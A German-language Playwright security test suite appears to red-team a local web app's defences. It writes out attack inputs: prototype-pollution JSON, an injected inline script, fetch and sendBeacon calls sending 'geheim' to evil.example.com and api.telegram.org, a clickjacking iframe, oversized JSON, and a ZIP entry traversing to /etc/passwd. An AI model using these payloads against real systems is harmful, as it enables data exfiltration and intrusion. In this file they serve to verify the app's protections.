"""Rotes Team: Angriffe wie von außen. Prototype Pollution, CSP, Datenabfluss, Clickjacking, DoS, Sperre, Geheimnisse.
Alle Daten erfunden, nur die lokale App, keine fremden Server. Aufruf: python3 tests/browser/angriff.py"""
import asyncio, sys, os, http.server, threading
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__))); import sicherheit as T
from playwright.async_api import async_playwright
F = []
def ok(b, t, z=''):
    if not b: F.append(t); print('TREFFER', t, str(z)[:200])
    ok.n += 1
ok.n = 0

async def main():
    class H(T.S):
        def do_GET(self):
            if self.path == '/evil':
                self.send_response(200); self.send_header('Content-Type','text/html'); self.end_headers()
                self.wfile.write(b'<!DOCTYPE html><iframe src="/index.html"></iframe>'); return
            return super().do_GET()
    sv = http.server.ThreadingHTTPServer(('127.0.0.1', 0), H); threading.Thread(target=sv.serve_forever, daemon=True).start()
    U = 'http://localhost:%d/' % sv.server_address[1]
    async with async_playwright() as p:
        b = await p.chromium.launch()
        c = await b.new_context(viewport={'width':393,'height':852}, is_mobile=True, has_touch=True, locale='de-DE', timezone_id='Europe/Berlin', service_workers='block')
        await c.add_init_script("localStorage.setItem('ims-sprache','de');window.__csp=[];document.addEventListener('securitypolicyviolation',e=>__csp.push(e.violatedDirective))")
        erfolg = []
        c.on('response', lambda r: erfolg.append(r.status) if ('example.com' in r.url or 'evil' in r.url or 'telegram' in r.url) else None)
        g = await c.new_page(); g.on('dialog', lambda d: asyncio.ensure_future(d.dismiss()))
        J = g.evaluate; await g.goto(U); await g.wait_for_timeout(1400)
        await g.fill('#pw1', T.PW); await g.fill('#pw2', T.PW); await g.click('#lockBtn'); await g.wait_for_selector('body:not(.locked)', state='attached'); await g.wait_for_timeout(1200)

        # 1) Prototype Pollution über jeden JSON-Weg
        r = await J("""()=>{const V=['{"__proto__":{"P":1}}','{"a":{"__proto__":{"P":1}}}','{"__pro\\u0074o__":{"P":1}}','{"constructor":{"prototype":{"P":1}}}','{"x":{"constructor":{"prototype":{"P":1}}}}'];
          for(const v of V){try{IMSWache.json(v,{streng:true})}catch(e){}try{IMSWache.json(v)}catch(e){}}return ({}).P||null}""")
        ok(r is None, 'Prototype Pollution: Object.prototype verseucht', r)

        # 2) CSP erlaubt kein unsafe-eval, Inline-Skript wird blockiert
        csp = await J("[...document.querySelectorAll('meta')].map(m=>m.httpEquiv==='Content-Security-Policy'?m.content:'').join('')")
        ok("'unsafe-eval'" not in csp and "script-src 'self' blob: 'wasm-unsafe-eval'" in csp, 'CSP erlaubt unsafe-eval oder zu weit')
        await J("()=>{const s=document.createElement('script');s.textContent='window.INLINE=1';document.head.append(s)}"); await g.wait_for_timeout(300)
        ok(not await J("window.INLINE") and await J("__csp.includes('script-src-elem')"), 'Inline-Skript lief')

        # 3) Datenabfluss nach außen: keine Anfrage darf Erfolg haben
        await J("""async()=>{for(const u of['https://evil.example.com/klau','https://api.telegram.org/x']){try{await fetch(u,{method:'POST',body:'geheim'})}catch(e){}}
          try{navigator.sendBeacon('https://evil.example.com/b','x')}catch(e){}
          const s=document.createElement('script');s.src='https://example.com/x.js';document.head.append(s);
          new Image().src='https://evil.example.com/p.gif';await new Promise(r=>setTimeout(r,800))}""")
        await g.wait_for_timeout(400)
        ok(not [s for s in erfolg if s and 200 <= s < 400], 'Datenabfluss: Fremd-Anfrage hatte Erfolg', erfolg)

        # 4) Clickjacking: eingebettet bleibt gesperrt
        g2 = await c.new_page(); await g2.goto(U + 'evil'); await g2.wait_for_timeout(1400)
        fr = g2.frames[1] if len(g2.frames) > 1 else None
        ok(fr and await fr.evaluate("document.body.classList.contains('locked') && ($('lockForm')||{}).textContent.includes('Sicherheit')"), 'Eingebettet nicht gesperrt')
        await g2.close()

        # 5) DoS: tiefe Verschachtelung und Übergröße werden abgewiesen
        r = await J("""()=>{let o={};try{IMSWache.json('['.repeat(200)+']'.repeat(200))}catch(e){o.tief=e.c}
          try{IMSWache.json('{"a":"'+'x'.repeat(90*1024*1024)+'"}')}catch(e){o.gross=e.c}return o}""")
        ok(r.get('tief') == 'W-TIEF' and r.get('gross') == 'W-GROSS', 'DoS-Grenze fehlt', r)

        # 6) Sperre: lässt sich durch Speicher-Manipulation nicht dauerhaft aushebeln
        r = await J("""()=>{localStorage.removeItem('ims-fehl');for(let i=0;i<6;i++)IMSPasswort.falsch();return IMSPasswort.warten()}""")
        ok(r > 0, 'Bremse greift nach 6 Fehlversuchen nicht', r)

        # 7) Geheimnisse: nichts Lesbares in localStorage, Hauptschlüssel nicht auslesbar
        r = await J("""()=>({ls:Object.keys(localStorage), ex: window.KEY?window.KEY.extractable:null})""")
        ok(all(k in ('ims-sprache','ims-fehl','ims-fid','ims-logo') for k in r['ls']), 'Unerwarteter localStorage-Eintrag', r['ls'])
        ok(r['ex'] in (False, None), 'Hauptschlüssel ist auslesbar', r['ex'])

        # 8) ZIP mit Pfad-Ausbruch wird abgewiesen
        r = await J("""async()=>{const z=new JSZip();z.file('../../../etc/passwd','x');const b=await z.generateAsync({type:'uint8array'});try{await IMSWache.zip(b)}catch(e){return e.c}return 'durch'}""")
        ok(r == 'W-PFAD', 'Pfad-Ausbruch in ZIP nicht abgewiesen', r)

        sv.shutdown(); await b.close()
        print('%d Angriffe, %d Treffer' % (ok.n, len(F)))
        return 1 if F else 0

if __name__ == '__main__':
    sys.exit(asyncio.run(main()))
